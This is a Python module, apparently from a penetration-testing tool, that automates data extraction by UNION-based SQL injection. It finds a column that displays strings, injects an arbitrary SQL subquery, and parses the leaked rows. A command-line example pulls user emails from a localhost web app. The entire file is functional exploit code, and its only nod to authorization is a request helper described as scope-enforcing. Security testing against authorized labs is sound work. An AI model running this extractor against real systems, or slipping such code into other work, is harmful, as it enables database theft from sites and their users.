"""
UNION Extract — Level 2: extraction via UNION-based SQL injection.

After UNION injection is confirmed (via union_engine), this module:
    1. Finds a string-capable column (one that displays in response)
    2. Injects an arbitrary SQL subquery into that column
    3. Returns the extracted data from the response
"""

import json as _json

from .union_engine import detect_union
from .request_helper import build_request, send_request


def _send_simple(url, param, value, method="GET", body=None, content_type=None):
    """Send through the central scope-enforcing request helper."""
    fu, fb, headers = build_request(method, url, param, value, body, content_type)
    response, _elapsed, error = send_request(method, fu, fb, headers)
    if error:
        print(f"  [SEND ERROR] {error}")
    return response


def _find_string_column(url, param, columns, prefix, suffix, base_value,
                        method="GET", body=None, content_type=None,
                        debug=False):
    """Return column index (0-based) that can display a string, or None.

    Uses UNION ALL (not UNION) to avoid deduplication removing our row.
    """
    # Try columns 1..N-1 first (avoid 0 = usually integer PK)
    order = list(range(1, columns)) + [0]
    for col_idx in order:
        marker = f"XTRCT{col_idx}MK"
        cols_expr = []
        for i in range(columns):
            if i == col_idx:
                cols_expr.append(f"'{marker}'")
            else:
                cols_expr.append("NULL")

        payload = f"{base_value}{prefix} UNION ALL SELECT {','.join(cols_expr)}{suffix}"
        resp = _send_simple(url, param, payload, method, body, content_type)

        if debug:
            status = resp.status_code if resp else "N/A"
            found = (marker in (resp.text or "")) if resp else False
            print(f"  [col {col_idx}] status={status}  marker={marker}  found={found}")
            if resp:
                print(f"    body[:300]: {resp.text[:300]!r}")

        if resp and marker in (resp.text or ""):
            return col_idx
    return None


def _parse_extracted(response_text):
    """Try to pull out the extracted string value from JSON response."""
    try:
        data = _json.loads(response_text)
    except Exception:
        return None

    rows = None
    if isinstance(data, dict):
        for key in ("data", "items", "results", "records"):
            if key in data and isinstance(data[key], list):
                rows = data[key]
                break
    elif isinstance(data, list):
        rows = data

    if rows is None:
        return None

    out = []
    for row in rows:
        if not isinstance(row, dict):
            continue
        if row.get("id") is None:
            values = [str(v) for v in row.values()
                      if v is not None and not isinstance(v, (dict, list))]
            if values:
                out.append(values)
    return out if out else None


def extract_data(url, param, subquery, method="GET", body=None,
                 content_type=None, base_value="test", debug=False):
    """Extract data via UNION injection using the given subquery.

    Example subquery: "SELECT group_concat(email) FROM Users"
    """
    # Step 1: confirm UNION
    union = detect_union(url, param, base_value=base_value,
                         method=method, body=body, content_type=content_type)
    if not union["confirmed"]:
        return {"confirmed": False, "error": "UNION not confirmed", "union": union}

    columns = union["columns"]
    prefix = union["prefix"]
    suffix = union["suffix"]

    # Step 2: find string-capable column
    col_idx = _find_string_column(url, param, columns, prefix, suffix,
                                   base_value, method, body, content_type,
                                   debug=debug)
    if col_idx is None:
        return {"confirmed": False,
                "error": "no string-capable column found",
                "columns": columns,
                "prefix": prefix,
                "suffix": suffix}

    # Step 3: inject subquery at that column
    cols_expr = []
    for i in range(columns):
        if i == col_idx:
            cols_expr.append(f"({subquery})")
        else:
            cols_expr.append("NULL")

    payload = f"{base_value}{prefix} UNION ALL SELECT {','.join(cols_expr)}{suffix}"
    resp = _send_simple(url, param, payload, method, body, content_type)

    if resp is None:
        return {"confirmed": False, "error": "request failed"}

    text = resp.text or ""
    parsed = _parse_extracted(text)

    return {
        "confirmed": True,
        "column": col_idx,
        "payload": payload,
        "response_text": text,
        "parsed": parsed,
        "subquery": subquery,
    }


def extract_table_data(url, param, table, column, method="GET", body=None,
                       content_type=None):
    subquery = f"SELECT group_concat({column}) FROM {table}"
    return extract_data(url, param, subquery,
                        method=method, body=body, content_type=content_type)


if __name__ == "__main__":
    import sys

    if len(sys.argv) < 4:
        print('usage: python -m core.union_extract "<url>" <param> "<subquery>"')
        print('example: python -m core.union_extract '
              '"http://localhost:3000/rest/products/search?q=test" q '
              '"SELECT group_concat(email) FROM Users"')
        sys.exit(1)

    target = sys.argv[1]
    p = sys.argv[2]
    subquery = sys.argv[3]

    method = "GET"
    body = None
    content_type = None
    i = 4
    while i < len(sys.argv):
        a = sys.argv[i]
        if a == "--method":
            method = sys.argv[i+1]; i += 2
        elif a == "--body":
            body = sys.argv[i+1]; i += 2
        elif a == "--content-type":
            content_type = sys.argv[i+1]; i += 2
        else:
            i += 1

    print(f"UNION extract on: {target}")
    print(f"Parameter: {p}")
    print(f"Subquery: {subquery}\n")

    r = extract_data(target, p, subquery,
                     method=method, body=body, content_type=content_type,
                     debug=True)

    if r["confirmed"]:
        print(f"\n✅ EXTRACTION SUCCEEDED")
        print(f"   column:    {r['column']}")
        print(f"   payload:   {r['payload']}")
        if r["parsed"]:
            print(f"\n   parsed rows ({len(r['parsed'])}):")
            for row in r["parsed"][:5]:
                for v in row:
                    s = str(v)
                    print(f"     - {s[:200]}{'...' if len(s) > 200 else ''}")
        else:
            print(f"\n   response (first 500 chars):")
            print(r["response_text"][:500])
    else:
        print(f"\n❌ EXTRACTION FAILED")
        print(f"   error: {r.get('error', 'unknown')}")
        if "columns" in r:
            print(f"   columns: {r['columns']}  prefix={r['prefix']!r}  suffix={r['suffix']!r}")